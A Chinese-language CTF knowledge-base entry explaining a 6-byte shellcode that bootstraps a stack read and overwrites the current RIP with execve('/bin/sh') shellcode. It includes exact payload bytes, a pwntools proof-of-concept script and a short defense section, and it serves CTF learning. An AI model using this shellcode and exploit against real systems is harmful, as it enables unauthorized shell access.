---
id: ctf-pwn-6byte-shellcode-push-rsp-edx-read-rip-overwrite
title: 6 字节 shellcode：push rsp; pop rsi; mov edx,esi; syscall 以栈指针低 32 位为长度 read(0,rsp,rdx)，二阶段从 rsp 覆写到当前 rip 处执行
type: scenario
domain: ctf
path: ctf/pwn
technique: 6byte-shellcode-push-rsp-edx-read-rip-overwrite
tags:
- ctf
- pwn
- shellcode
- syscall
- read
- stack-overwrite
- mmap
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1419
  verified_at: '2026-12-20T10:39:47+08:00'
  notes: 已对照原文核对：6 字节 54 5e 8b d6 0f 05 与原文 payload 逐字节一致，二阶段 0xb36 填充 + execve shellcode（add rdi,0xb4e=0xb36+0x18）与原文 z 数组一致；mmap 随机分配时相邻且栈为低地址的坑点在原文有述；偏移依赖该题布局已在边界注明。未实际复现。
url: /docs/ctf/pwn/ctf-pwn-6byte-shellcode-push-rsp-edx-read-rip-overwrite/
draft: false
kb_aliases:
- 6 字节 shellcode
- push rsp pop rsi mov edx esi syscall
- read 覆写 rip
- 相邻 mmap 栈覆写
- 短 shellcode 自举 read 栈
---

## 一句话结论

程序在跳转到用户 shellcode 前把寄存器清零且只允许 6 字节时，可用 `push rsp; pop rsi; mov edx, esi; syscall`（`54 5e 8b d6 0f 05`）：`rsi=rsp`、`rdx=rsp 低 32 位`（很大）→ `read(0, rsp, rdx)`，第二阶段数据从栈顶一路向上覆写，直到刚执行的 `syscall` 之后的 RIP 位置（两块等大 mmap 相邻、栈在低地址），在该位置放置 execve `/bin/sh` shellcode 即可拿 shell。

## 原理

- **入口寄存器现场**：程序在执行 shellcode 前“将所有寄存器置 0”，因此 `rax=0`（SYS_read）、`rdi=0`（stdin）、rdx/rsi 均为 0。
- **6 字节自举 read**：
  - `0x54` = `push rsp`；`0x5e` = `pop rsi` → `rsi = rsp`（读缓冲区取栈顶）
  - `0x8b 0xd6` = `mov edx, esi` → `rdx` 低 32 位 = rsp 低 32 位（高位为 0），得到一个巨大的读长度
  - `0x0f 0x05` = `syscall` → `read(0, rsp, rdx)`
- **内存布局（原文坑点）**：程序申请两块同样大小的 mmap；当 urandom 给的地址不满足 mmap 要求时会由内核随机分配，此时两块映射相邻，且用作栈的地址是低地址、shellcode 所在映射在高地址。于是从 `rsp` 起向上的 `read` 会先写栈区，再进入 shellcode 缓冲区。
- **覆写到当前 RIP**：`syscall` 是第一条 shellcode 的最后一条指令，read 返回后 RIP 指向 shellcode 里 `syscall` 的下一条（位于高地址的 shellcode 映射内）。第二阶段发送 `填充字节 * (rip - rsp) + 拿 shell 代码`：填充把 `rsp` 到当前 RIP 的整段内存覆盖（不影响已执行完的 syscall），把二阶段代码恰好放在 RIP 落点，read 返回后直接执行。
- **二阶段 shellcode**：原文用 `mov eax,59; mov rdi,rsi; add rdi,0xb4e; xor rdx,rdx; xor rsi,rsi; syscall; "/bin/sh"`——read 返回后 `rsi` 仍等于 `rsp`，`0xb4e = 0xb36（rip 偏移）+ 0x18（字符串在二阶段内的偏移）`，直接 `execve("/bin/sh", NULL, NULL)`。

## 触发条件

- shellcode 长度限制为 6 字节；进入 shellcode 时 `rax/rdi` 为 0（清零或恰好 `read` 号与 stdin fd）。
- `rsp` 指向可写内存且与 shellcode 缓冲区地址关系固定（原文为两块等大 mmap 相邻、栈低地址），能算出 `rip - rsp`。
- 题目允许在 shellcode 执行期间继续 `read` 输入（无 seccomp 拦 read/execve）。

## 利用步骤

1. 发送 6 字节：`b"\x54\x5e\x8b\xd6\x0f\x05"`。
2. 计算偏移 `off = 当前 RIP - rsp`（原文 0xb36），发送 `b"b"*off + stage2`；stage2 用 `rsi(=rsp)` 加 `off+0x18` 定位字符串。
3. read 返回后 RIP 落在二阶段代码上，`execve("/bin/sh")` 拿 shell。

## PoC

```python
from pwn import *
p = remote(host, port)
p.readuntil('shellcode:')
payload = chr(0x54) + chr(0x5e) + chr(0x8b) + chr(0xd6) + chr(0x0F) + chr(0x05)
p.send(payload)

# 二阶段：b'x'*0xb36 + execve("/bin/sh")，其中 0xb36 是 rsp 到当前 RIP 的距离
z = [0xB8, 0x3B, 0x00, 0x00, 0x00, 0x48, 0x8B, 0xFE, 0x48, 0x81, 0xC7, 0x4E, 0x0B, 0x00, 0x00, 0x4B,
     0x48, 0x33, 0xD2, 0x48, 0x33, 0xF6, 0x0F, 0x05, 0x2F, 0x62, 0x69, 0x6E, 0x2F, 0x73, 0x68, 0x00]
zz = ''.join(chr(i) for i in z)
payload = 'b' * 0xb36 + zz
p.writeline(payload)
p.interactive()
```

说明：`0x4E,0x0B,0x00,0x00` = `add rdi, 0xb4e`；`"/bin/sh\0"` 位于 stage2 偏移 0x18。

## 变体与关联

- 关联：`[[ctf-pwn-shellcode-7byte-xchg-read-getdents-dir-bruteforce]]`（同型短 shellcode 自举 read，改用 `xchg rdi,rsi; mov dl,0x80`，7 字节）。
- 关联：`[[binary-pwn-sandbox-escape-register-reuse-reread-staging]]`（复用现场寄存器构造 reread 桩，0xb 字节，读入同一缓冲区自然衔接）。
- 关联：`[[ctf-pwn-4byte-shellcode-push-r9-pop-rax-printf-length-oracle]]`（同为字节受限 shellcode 技巧）。
- 边界：偏移 0xb36 依赖该题两块 mmap 相邻且栈为低地址的布局，换环境需重新确定 `rip - rsp`；原文未给出题目二进制名/偏移来源细节。

## 检测与防御

- CTF 层面：短 shellcode 题应检查入口寄存器（清零 + rsp/RWX 缓冲区相邻）是否给了 `push rsp; pop rsi; mov edx,esi; syscall` 这类自举 read 的条件；限制二次 read、把栈设为不可执行或不相邻可阻断。
- 实际系统：W^X / 不可执行栈可阻止此类栈上二阶段执行。
